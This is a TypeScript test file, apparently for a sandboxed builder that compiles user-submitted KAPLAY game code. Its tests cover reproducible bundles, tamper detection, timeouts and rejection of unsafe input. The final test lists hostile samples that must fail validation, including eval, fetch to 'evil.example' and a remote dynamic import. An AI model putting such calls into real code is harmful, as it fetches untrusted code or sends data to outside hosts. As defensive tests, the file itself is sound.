import test from 'node:test';
import assert from 'node:assert/strict';
import {
  buildPrivateSourceBundle,
  verifyPrivateSourceBundle,
  PRIVATE_BUNDLE_FORMAT,
} from '../packages/cartridge/src/isolated-builder.ts';
import { runIsolatedSourceBuild } from '../tools/isolated-source-build-worker.ts';

const VALID_TS_KAPLAY_SOURCE = `
import kaplay from 'kaplay';

interface PlayerState {
  score: number;
}

export default function startGame(): PlayerState {
  const k = kaplay({ width: 160, height: 144 });
  const state: PlayerState = { score: 0 };
  k.onUpdate(() => {
    state.score += 1;
  });
  return state;
}
`;

const BASE_REQUEST = {
  engine: 'kaplay',
  version: '3001.0.19',
  language: 'typescript' as const,
  source: VALID_TS_KAPLAY_SOURCE,
};

test('isolated child worker builds reproducible byte-identical bundles across separate processes', async () => {
  const [a, b] = await Promise.all([
    runIsolatedSourceBuild(BASE_REQUEST),
    runIsolatedSourceBuild(BASE_REQUEST),
  ]);

  assert.equal(a.status, 'ready');
  assert.equal(b.status, 'ready');
  if (a.status !== 'ready' || b.status !== 'ready') return;

  assert.equal(a.bundle.format, PRIVATE_BUNDLE_FORMAT);
  assert.equal(a.bundle.engine.id, 'kaplay');
  assert.equal(a.bundle.engine.version, '3001.0.19');
  assert.equal(a.bundle.deviceProfile, 'slopboy-1000');
  assert.equal(a.bundle.bundleDigest, b.bundle.bundleDigest);
  assert.equal(a.sha256, b.sha256);
  assert.deepEqual(a.bytes, b.bytes);

  // TypeScript interfaces & type annotations must be stripped in compiled ES2022 JS
  assert.ok(!a.bundle.compiledJs.includes('interface PlayerState'));
  assert.ok(a.bundle.compiledJs.includes('export default function startGame'));
  assert.equal(verifyPrivateSourceBundle(a.bundle), true);

  // Tampering with compiledJs invalidates bundleDigest
  assert.equal(
    verifyPrivateSourceBundle({ ...a.bundle, compiledJs: a.bundle.compiledJs + '// tampered' }),
    false,
  );
});

test('disallowed imports, HTML pages, and missing default exports fail closed with diagnostics', async () => {
  const disallowedImport = await runIsolatedSourceBuild({
    ...BASE_REQUEST,
    source: `import fs from 'node:fs';\nexport default function g() { return fs; }`,
  });
  assert.equal(disallowedImport.status, 'failed');
  if (disallowedImport.status === 'failed') {
    assert.equal(disallowedImport.code, 'VALIDATION_FAILED');
    assert.ok(disallowedImport.diagnostics.length > 0);
  }

  const htmlInput = buildPrivateSourceBundle({
    ...BASE_REQUEST,
    source: `<!doctype html><html><body><script>alert(1)</script></body></html>`,
  });
  assert.equal(htmlInput.status, 'failed');
  if (htmlInput.status === 'failed') {
    assert.equal(htmlInput.code, 'VALIDATION_FAILED');
  }

  const noDefaultExport = buildPrivateSourceBundle({
    ...BASE_REQUEST,
    source: `import kaplay from 'kaplay';\nexport const x = kaplay;`,
  });
  assert.equal(noDefaultExport.status, 'failed');
  if (noDefaultExport.status === 'failed') {
    assert.equal(noDefaultExport.code, 'VALIDATION_FAILED');
  }
});

test('malformed build inputs fail closed without crashing the supervisor', async () => {
  const result = await runIsolatedSourceBuild('not-an-object');
  assert.equal(result.status, 'failed');
  if (result.status === 'failed') {
    assert.equal(result.code, 'VALIDATION_FAILED');
  }
});

test('wall-clock timeout terminates the isolated child worker cleanly', async () => {
  const result = await runIsolatedSourceBuild(BASE_REQUEST, { timeoutMs: 1 });
  assert.equal(result.status, 'failed');
  if (result.status === 'failed') {
    assert.equal(result.code, 'TIMEOUT');
  }
});

test('dollar replacement patterns survive intact and disallowed runtime APIs are rejected', () => {
  const withDollars = buildPrivateSourceBundle({
    ...BASE_REQUEST,
    source: `
import kaplay from 'kaplay';
export default function startGame() {
  const pattern = "$$ $& $\` $' $1";
  const k = kaplay({ width: 160, height: 144 });
  return { k, pattern };
}
`,
  });
  assert.equal(withDollars.status, 'ready');
  if (withDollars.status === 'ready') {
    assert.ok(withDollars.bundle.compiledJs.includes("$$ $& $` $' $1"));
    assert.equal(verifyPrivateSourceBundle(withDollars.bundle), true);
  }

  for (const hostile of [
    `export default function g() { return eval('1+1'); }`,
    `export default function g() { return new Function('return 1')(); }`,
    `export default function g() { return fetch('https://evil.example'); }`,
    `export default function g() { return import('https://evil.example/a.js'); }`,
  ]) {
    const res = buildPrivateSourceBundle({ ...BASE_REQUEST, source: hostile });
    assert.equal(res.status, 'failed', `expected failure for: ${hostile}`);
    if (res.status === 'failed') {
      assert.equal(res.code, 'VALIDATION_FAILED');
    }
  }
});

